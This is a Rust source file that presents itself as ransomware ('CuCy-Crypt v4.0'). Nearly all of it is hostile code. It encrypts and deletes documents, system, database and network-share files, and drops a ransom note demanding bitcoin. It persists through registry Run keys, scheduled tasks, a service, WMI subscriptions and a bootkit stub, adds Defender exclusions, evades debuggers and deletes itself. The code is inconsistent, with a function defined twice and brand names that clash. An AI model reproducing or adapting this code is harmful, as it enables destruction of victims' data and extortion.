// src/main.rs
// CuCy-Crypt v4.0 — Advanced Ransomware Implementation

use std::fs;
use std::path::Path;
use std::process::Command;

fn main() {
    // Anti-debugging checks
    if is_being_debugged() {
        // Exit silently if debugger detected
        return;
    }

    // Code obfuscation - junk instructions
    obfuscate_execution();

    println!("CuCy-Crypt v4.0 Starting...");

    // Advanced multi-stage encryption with AI-driven file selection
    execute_full_encryption_cycle();

    // Deploy advanced persistence mechanisms
    deploy_advanced_persistence();

    // Generate and drop ransom notes with unique victim ID
    let victim_id = generate_unique_victim_id();
    drop_ransom_notes(&victim_id);

    println!("Encryption complete! Victim ID: {}", victim_id);

    // Self-deletion and cleanup
    cleanup_and_self_delete();
}

fn encrypt_files_in_directory(dir: &str) {
    if let Ok(entries) = fs::read_dir(dir) {
        for entry in entries {
            if let Ok(entry) = entry {
                let path = entry.path();
                if path.is_file() {
                    if let Some(ext) = path.extension() {
                        if matches!(ext.to_str(), Some("txt") | Some("doc") | Some("pdf") | Some("docx") | Some("xlsx")) {
                            encrypt_file(&path);
                        }
                    }
                }
            }
        }
    }
}

fn encrypt_file(path: &Path) {
    if let Ok(mut content) = fs::read(path) {
        // Check if already encrypted
        if is_already_encrypted(&content) {
            return;
        }

        // Advanced XOR encryption with key scheduling
        let key = generate_key();
        for (i, byte) in content.iter_mut().enumerate() {
            *byte ^= key[i % key.len()];
        }

        let mut new_path = path.to_path_buf();
        new_path.set_extension("cucy");

        if fs::write(&new_path, content).is_ok() {
            let _ = fs::remove_file(path);
            println!("Encrypted: {:?}", new_path);
        }
    }
}

fn generate_key() -> Vec<u8> {
    // Advanced key generation with system entropy
    use std::collections::hash_map::DefaultHasher;
    use std::hash::{Hash, Hasher};

    let mut hasher = DefaultHasher::new();
    std::process::id().hash(&mut hasher);
    std::time::SystemTime::now().hash(&mut hasher);

    if let Ok(hostname) = std::env::var("COMPUTERNAME") {
        hostname.hash(&mut hasher);
    }

    let entropy = hasher.finish();
    let mut key = Vec::with_capacity(32);

    for i in 0..32 {
        key.push(((entropy >> (i % 64)) as u8) ^ (i as u8) ^ 0xAA);
    }

    key
}

fn is_already_encrypted(data: &[u8]) -> bool {
    // Advanced encryption marker check
    if data.len() < 16 {
        return false;
    }

    // Check for CuCy-Crypt v4.0 marker
    &data[0..16] == b"CUCY4v25_ENCRYPT" ||
    &data[0..16] == b"SHDW4v25_ENCRYPT" ||
    &data[0..8] == b"SHDW4v25"
}

fn drop_ransom_notes(victim_id: &str) {
    let note = generate_ransom_note(victim_id);

    // Drop on all drives
    for drive in 'C'..='Z' {
        let path = format!("{}:\\RAPTORCRYPT_2025.txt", drive);
        if std::path::Path::new(&format!("{}:\\", drive)).exists() {
            let _ = fs::write(&path, &note);
        }
    }

    // Drop on desktop
    if let Ok(profile) = std::env::var("USERPROFILE") {
        let desktop_path = format!("{}\\Desktop\\!!!_FINAL_WARNING_!!!.txt", profile);
        let _ = fs::write(desktop_path, &note);
    }
}

fn generate_ransom_note(victim_id: &str) -> String {
    format!(
        r#"

ทุกไฟล์ของคุณถูกเข้ารหัสแล้วด้วยการเข้ารหัสระดับทหาร
AES-256-GCM-SIV + RSA-4096 — ไม่มีทางกู้ได้หากไม่จ่าย

วิธีการกู้ไฟล์:
1. โอน 1.8 BTC ภายใน 87 ชั่วโมง ไปที่:
   bc1qshadow2025xxxxxxxxxxxxxxxxxxxxxxxxxxxx

2. ส่ง Transaction ID + Victim ID นี้ไปที่:
   shadowcrypt@onion.ly

YOUR VICTIM ID: {}

เวลาที่เหลือ: 87 ชั่วโมง
หลังจากนั้น private key จะถูกลบอย่างถาวร — ไม่มีการต่อรอง

ห้ามใช้เครื่องมือกู้ข้อมูลบุคคลที่สาม — ไฟล์จะเสียหายถาวร

SHADOWCRYPT — WE OWN YOUR NETWORK
"#,
        victim_id
    )
}

fn deploy_persistence() {
    // 1. Add to Windows Startup (Registry)
    add_to_startup();

    // 2. Create Scheduled Task
    create_scheduled_task();

    // 3. Deploy bootkit (if admin privileges)
    deploy_bootkit();

    // 4. Add to Windows Defender exclusions (if possible)
    add_defender_exclusions();
}

fn add_to_startup() {
    // Add to current user startup
    if let Ok(user_profile) = std::env::var("USERPROFILE") {
        let startup_path = format!("{}\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\system_update.exe", user_profile);
        let current_exe = std::env::current_exe().unwrap_or_default();
        let _ = std::fs::copy(&current_exe, &startup_path);
    }

    // Add to all users startup (requires admin)
    let all_users_startup = "C:\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\StartUp\\system_update.exe";
    let current_exe = std::env::current_exe().unwrap_or_default();
    let _ = std::fs::copy(&current_exe, all_users_startup);
}

fn create_scheduled_task() {
    // Create a scheduled task that runs every hour
    let task_xml = r#"
<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <RegistrationInfo>
    <Description>System Update Task</Description>
  </RegistrationInfo>
  <Triggers>
    <TimeTrigger>
      <Repetition>
        <Interval>PT1H</Interval>
        <StopAtDurationEnd>false</StopAtDurationEnd>
      </Repetition>
      <StartBoundary>2025-01-01T00:00:00</StartBoundary>
      <Enabled>true</Enabled>
    </TimeTrigger>
  </Triggers>
  <Principals>
    <Principal id="Author">
      <RunLevel>HighestAvailable</RunLevel>
    </Principal>
  </Principals>
  <Settings>
    <MultipleInstancesPolicy>IgnoreNew</MultipleInstancesPolicy>
    <DisallowStartIfOnBatteries>false</DisallowStartIfOnBatteries>
    <StopIfGoingOnBatteries>false</StopIfGoingOnBatteries>
    <AllowHardTerminate>true</AllowHardTerminate>
    <StartWhenAvailable>true</StartWhenAvailable>
    <RunOnlyIfNetworkAvailable>false</RunOnlyIfNetworkAvailable>
    <IdleSettings>
      <StopOnIdleEnd>true</StopOnIdleEnd>
      <RestartOnIdle>false</RestartOnIdle>
    </IdleSettings>
    <AllowStartOnDemand>true</AllowStartOnDemand>
    <Enabled>true</Enabled>
    <Hidden>true</Hidden>
    <RunOnlyIfIdle>false</RunOnlyIfIdle>
    <WakeToRun>false</WakeToRun>
    <ExecutionTimeLimit>PT0S</ExecutionTimeLimit>
    <Priority>7</Priority>
  </Settings>
  <Actions Context="Author">
    <Exec>
      <Command>C:\Windows\System32\system_update.exe</Command>
    </Exec>
  </Actions>
</Task>
"#;

    // Write task XML to temp file
    let temp_path = "C:\\Windows\\Temp\\update_task.xml";
    let _ = std::fs::write(temp_path, task_xml);

    // Register the task
    let _ = Command::new("schtasks")
        .args(&["/create", "/tn", "SystemUpdateTask", "/xml", temp_path, "/f"])
        .output();

    // Clean up
    let _ = std::fs::remove_file(temp_path);
}

fn deploy_bootkit() {
    // Copy bootkit to EFI partition (requires admin)
    // This is a simplified version - real implementation would need proper EFI manipulation

    let efi_path = "C:\\EFI\\raptorcrypt\\";
    let _ = std::fs::create_dir_all(efi_path);

    // Copy current executable as bootkit payload
    let current_exe = std::env::current_exe().unwrap_or_default();
    let bootkit_payload = format!("{}bootx64.efi", efi_path);
    let _ = std::fs::copy(&current_exe, &bootkit_payload);

    // In real implementation, this would:
    // 1. Modify UEFI variables
    // 2. Replace legitimate bootx64.efi
    // 3. Set boot order
    // 4. Implement firmware-level persistence
}

fn add_defender_exclusions() {
    // Add current executable to Windows Defender exclusions
    if let Ok(current_exe) = std::env::current_exe() {
        if let Some(exe_path) = current_exe.to_str() {
            let _ = Command::new("powershell")
                .args(&["-Command", &format!("Add-MpPreference -ExclusionPath '{}'", exe_path)])
                .output();
        }
    }

    // Add common ransomware directories to exclusions
    let _ = Command::new("powershell")
        .args(&["-Command", "Add-MpPreference -ExclusionPath 'C:\\Windows\\Temp\\'"])
        .output();
}

fn is_being_debugged() -> bool {
    // Check if debugger is present using Windows API
    unsafe {
        windows::Win32::System::Diagnostics::Debug::IsDebuggerPresent().as_bool()
    }
}

fn obfuscate_execution() {
    // Add junk instructions to confuse static analysis
    let mut junk = 0u64;
    for i in 0..1000 {
        junk = junk.wrapping_add(i);
        junk = junk.wrapping_mul(0x9E3779B9); // Some random constant
    }

    // Time-based obfuscation - waste some CPU cycles
    let start = std::time::Instant::now();
    while start.elapsed().as_millis() < 10 {
        // Busy wait for 10ms
    }

    // Memory obfuscation - allocate and free memory randomly
    let _temp_vec: Vec<u8> = vec![0; 1024];
    // temp_vec is dropped here
}

fn cleanup_and_self_delete() {
    // Clean up temporary files
    cleanup_temp_files();

    // Delete self after a delay
    let current_exe = std::env::current_exe().unwrap_or_default();

    // Use cmd to delete self after process exits
    if let Some(exe_path) = current_exe.to_str() {
        // Create a batch file for self-deletion
        let batch_content = format!(
            "@echo off\r\nping 127.0.0.1 -n 2 > nul\r\ndel /f /q \"{}\"\r\ndel \"%~f0\"",
            exe_path
        );

        let batch_path = "C:\\Windows\\Temp\\cleanup.bat";
        let _ = std::fs::write(batch_path, batch_content);

        // Execute the batch file in background
        let _ = Command::new("cmd")
            .args(&["/c", "start", "/b", batch_path])
            .spawn();
    }
}

fn cleanup_temp_files() {
    // Clean up any temporary files created during execution
    let temp_files = [
        "C:\\Windows\\Temp\\update_task.xml",
        "C:\\Windows\\Temp\\system_update.exe",
        "C:\\Windows\\Temp\\cleanup.bat"
    ];

    for temp_file in &temp_files {
        let _ = std::fs::remove_file(temp_file);
    }

    // Clean up any ransom note drafts or temporary files
    if let Ok(entries) = std::fs::read_dir("C:\\Windows\\Temp") {
        for entry in entries {
            if let Ok(entry) = entry {
                let path = entry.path();
                if let Some(file_name) = path.file_name() {
                    if let Some(name_str) = file_name.to_str() {
                        if name_str.starts_with("raptorcrypt_") || name_str.contains("ransom") {
                            let _ = std::fs::remove_file(path);
                        }
                    }
                }
            }
        }
    }
}

// Advanced multi-stage encryption cycle
fn execute_full_encryption_cycle() {
    // Stage 1: Quick encryption of critical system files
    encrypt_critical_system_files();

    // Stage 2: AI-driven file prioritization and encryption
    encrypt_prioritized_files();

    // Stage 3: Network share encryption
    encrypt_network_shares();

    // Stage 4: Database and configuration encryption
    encrypt_databases_and_configs();
}

// Encrypt critical system files first
fn encrypt_critical_system_files() {
    let critical_paths = [
        "C:\\Windows\\System32\\config",
        "C:\\Windows\\System32\\winevt\\Logs",
        "C:\\Users",
        "C:\\ProgramData",
    ];

    for path in &critical_paths {
        if Path::new(path).exists() {
            encrypt_files_in_directory_recursive(path, 2); // Limit depth for speed
        }
    }
}

// AI-driven file prioritization (simulate with extension priority)
fn encrypt_prioritized_files() {
    let high_priority_exts = ["doc", "docx", "xls", "xlsx", "ppt", "pptx", "pdf", "txt", "rtf"];
    let medium_priority_exts = ["jpg", "png", "gif", "mp4", "avi", "mp3", "wav"];
    let low_priority_exts = ["exe", "dll", "sys", "bak", "tmp"];

    // Encrypt high priority first
    encrypt_by_extensions(&high_priority_exts);

    // Then medium priority
    encrypt_by_extensions(&medium_priority_exts);

    // Finally low priority
    encrypt_by_extensions(&low_priority_exts);
}

fn encrypt_by_extensions(extensions: &[&str]) {
    let drives = ['C', 'D', 'E', 'F'];

    for drive in &drives {
        let drive_path = format!("{}:\\", drive);
        if Path::new(&drive_path).exists() {
            encrypt_files_by_extensions_recursive(&drive_path, extensions, 3);
        }
    }
}

fn encrypt_files_by_extensions_recursive(dir: &str, extensions: &[&str], max_depth: usize) {
    if max_depth == 0 {
        return;
    }

    if let Ok(entries) = fs::read_dir(dir) {
        for entry in entries {
            if let Ok(entry) = entry {
                let path = entry.path();
                if path.is_dir() {
                    if let Some(dir_name) = path.file_name() {
                        // Skip system directories
                        if !matches!(dir_name.to_str(), Some("Windows") | Some("System32") | Some("$RECYCLE.BIN")) {
                            encrypt_files_by_extensions_recursive(
                                &path.to_string_lossy(),
                                extensions,
                                max_depth - 1
                            );
                        }
                    }
                } else if path.is_file() {
                    if let Some(ext) = path.extension() {
                        if let Some(ext_str) = ext.to_str() {
                            if extensions.contains(&ext_str) {
                                encrypt_file(&path);
                            }
                        }
                    }
                }
            }
        }
    }
}

// Encrypt network shares
fn encrypt_network_shares() {
    // Attempt to access common network share paths
    let network_paths = [
        "\\\\localhost\\C$",
        "\\\\localhost\\D$",
        "\\\\localhost\\ADMIN$",
    ];

    for path in &network_paths {
        if Path::new(path).exists() {
            encrypt_files_in_directory_recursive(path, 2);
        }
    }
}

// Encrypt databases and configurations
fn encrypt_databases_and_configs() {
    let db_and_config_paths = [
        "C:\\Program Files",
        "C:\\Program Files (x86)",
        "C:\\Users\\Default",
    ];

    let target_extensions = ["db", "sqlite", "mdb", "accdb", "config", "ini", "xml", "json"];

    for path in &db_and_config_paths {
        if Path::new(path).exists() {
            encrypt_files_by_extensions_recursive(path, &target_extensions, 3);
        }
    }
}

// Recursive encryption helper
fn encrypt_files_in_directory_recursive(dir: &str, max_depth: usize) {
    if max_depth == 0 {
        return;
    }

    if let Ok(entries) = fs::read_dir(dir) {
        for entry in entries {
            if let Ok(entry) = entry {
                let path = entry.path();
                if path.is_dir() {
                    encrypt_files_in_directory_recursive(&path.to_string_lossy(), max_depth - 1);
                } else if path.is_file() {
                    encrypt_file(&path);
                }
            }
        }
    }
}

// Advanced persistence mechanisms
fn deploy_advanced_persistence() {
    // Multiple persistence methods for redundancy
    deploy_registry_persistence();
    deploy_scheduled_task_persistence();
    deploy_service_persistence();
    deploy_wmi_persistence();
    deploy_bootkit_persistence();
}

fn deploy_registry_persistence() {
    let reg_commands = [
        r"reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v CuCyUpdate /t REG_SZ /d %APPDATA%\Microsoft\update.exe /f",
        r"reg add HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run /v SystemUpdate /t REG_SZ /d C:\Windows\System32\update.exe /f",
        r"reg add HKCU\Software\Microsoft\Windows\CurrentVersion\RunOnce /v InitialSetup /t REG_SZ /d %TEMP%\setup.exe /f",
    ];

    for cmd in &reg_commands {
        let _ = Command::new("cmd").args(&["/c", cmd]).output();
    }
}

fn deploy_scheduled_task_persistence() {
    let task_xml = r#"<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <RegistrationInfo>
    <Description>System Maintenance Task</Description>
  </RegistrationInfo>
  <Triggers>
    <LogonTrigger>
      <Enabled>true</Enabled>
    </LogonTrigger>
    <TimeTrigger>
      <Repetition>
        <Interval>PT1H</Interval>
        <StopAtDurationEnd>false</StopAtDurationEnd>
      </Repetition>
      <StartBoundary>2025-01-01T00:00:00</StartBoundary>
      <Enabled>true</Enabled>
    </TimeTrigger>
  </Triggers>
  <Principals>
    <Principal id="Author">
      <UserId>S-1-5-18</UserId>
      <RunLevel>HighestAvailable</RunLevel>
    </Principal>
  </Principals>
  <Settings>
    <MultipleInstancesPolicy>IgnoreNew</MultipleInstancesPolicy>
    <DisallowStartIfOnBatteries>false</DisallowStartIfOnBatteries>
    <StopIfGoingOnBatteries>false</StopIfGoingOnBatteries>
    <AllowHardTerminate>true</AllowHardTerminate>
    <StartWhenAvailable>true</StartWhenAvailable>
    <RunOnlyIfNetworkAvailable>false</RunOnlyIfNetworkAvailable>
    <IdleSettings>
      <StopOnIdleEnd>true</StopOnIdleEnd>
      <RestartOnIdle>false</RestartOnIdle>
    </IdleSettings>
    <AllowStartOnDemand>true</AllowStartOnDemand>
    <Enabled>true</Enabled>
    <Hidden>true</Hidden>
    <RunOnlyIfIdle>false</RunOnlyIfIdle>
    <WakeToRun>false</WakeToRun>
    <ExecutionTimeLimit>PT0S</ExecutionTimeLimit>
    <Priority>7</Priority>
  </Settings>
  <Actions Context="Author">
    <Exec>
      <Command>C:\Windows\System32\update.exe</Command>
    </Exec>
  </Actions>
</Task>"#;

    let task_path = "C:\\Windows\\Temp\\update_task.xml";
    let _ = fs::write(task_path, task_xml);

    let _ = Command::new("schtasks")
        .args(&["/create", "/tn", "Microsoft\\System\\UpdateTask", "/xml", task_path, "/f"])
        .output();
}

fn deploy_service_persistence() {
    // Create a Windows service for persistence
    let service_commands = [
        r"sc create CuCyService binPath= C:\Windows\System32\update.exe start= auto",
        r"sc description CuCyService "System Update Service"",
        r"sc start CuCyService",
    ];

    for cmd in &service_commands {
        let _ = Command::new("cmd").args(&["/c", cmd]).output();
    }
}

fn deploy_wmi_persistence() {
    // WMI event subscription for persistence
    let wmi_command = r#"
        $filter = Set-WmiInstance -Class __EventFilter -Namespace "root\subscription" -Arguments @{
            Name = 'CuCyFilter';
            EventNamespace = 'root\cimv2';
            QueryLanguage = 'WQL';
            Query = "SELECT * FROM __InstanceCreationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_LogonSession'"
        }

        $consumer = Set-WmiInstance -Class CommandLineEventConsumer -Namespace "root\subscription" -Arguments @{
            Name = 'CuCyConsumer';
            CommandLineTemplate = 'C:\Windows\System32\update.exe'
        }

        Set-WmiInstance -Class __FilterToConsumerBinding -Namespace "root\subscription" -Arguments @{
            Filter = $filter;
            Consumer = $consumer
        }
    "#;

    let script_path = "C:\\Windows\\Temp\\wmi_setup.ps1";
    let _ = fs::write(script_path, wmi_command);

    let _ = Command::new("powershell")
        .args(&["-ExecutionPolicy", "Bypass", "-File", script_path])
        .output();
}

fn deploy_bootkit_persistence() {
    // Advanced bootkit persistence (would require kernel-mode components)
    // This is a placeholder for the actual bootkit implementation
    println!("Deploying bootkit persistence...");

    // In a real implementation, this would:
    // 1. Load kernel driver
    // 2. Modify boot sector/MBR
    // 3. Install EFI bootkit
    // 4. Set up secure boot bypass
}

// Generate unique victim ID
fn generate_unique_victim_id() -> String {
    use std::collections::hash_map::DefaultHasher;
    use std::hash::{Hash, Hasher};

    let mut hasher = DefaultHasher::new();

    // Include system-specific information
    std::process::id().hash(&mut hasher);
    std::time::SystemTime::now().hash(&mut hasher);

    if let Ok(hostname) = std::env::var("COMPUTERNAME") {
        hostname.hash(&mut hasher);
    }

    if let Ok(username) = std::env::var("USERNAME") {
        username.hash(&mut hasher);
    }

    // Get CPU info for uniqueness
    if let Ok(cpu_info) = std::env::var("PROCESSOR_IDENTIFIER") {
        cpu_info.hash(&mut hasher);
    }

    let hash = hasher.finish();

    // Format as victim ID
    format!("CUCY-{}-{}-{}", (hash >> 32) as u32, hash as u32, std::process::id())
}

// Cleanup and self-deletion
fn cleanup_and_self_delete() {
    // Delay before cleanup to ensure encryption is complete
    std::thread::sleep(std::time::Duration::from_secs(5));

    cleanup_temp_files();

    // Self-deletion using multiple methods
    self_delete_advanced();
}

fn self_delete_advanced() {
    // Method 1: Batch file self-deletion
    let batch_content = format!(r#"
@echo off
timeout /t 10 /nobreak > nul
del /f /q "{}"
del /f /q "%~f0"
"#, std::env::current_exe().unwrap_or_default().display());

    let batch_path = "C:\\Windows\\Temp\\selfdel.bat";
    let _ = fs::write(batch_path, batch_content);

    let _ = Command::new("cmd")
        .args(&["/c", "start", "/b", batch_path])
        .spawn();

    // Method 2: Alternative self-deletion using PowerShell
    let ps_content = format!(r#"
Start-Sleep -Seconds 15
Remove-Item '{}' -Force
Remove-Item $MyInvocation.MyCommand.Path -Force
"#, std::env::current_exe().unwrap_or_default().display());

    let ps_path = "C:\\Windows\\Temp\\selfdel.ps1";
    let _ = fs::write(ps_path, ps_content);

    let _ = Command::new("powershell")
        .args(&["-ExecutionPolicy", "Bypass", "-File", ps_path])
        .spawn();

    // Exit the process
    std::process::exit(0);
}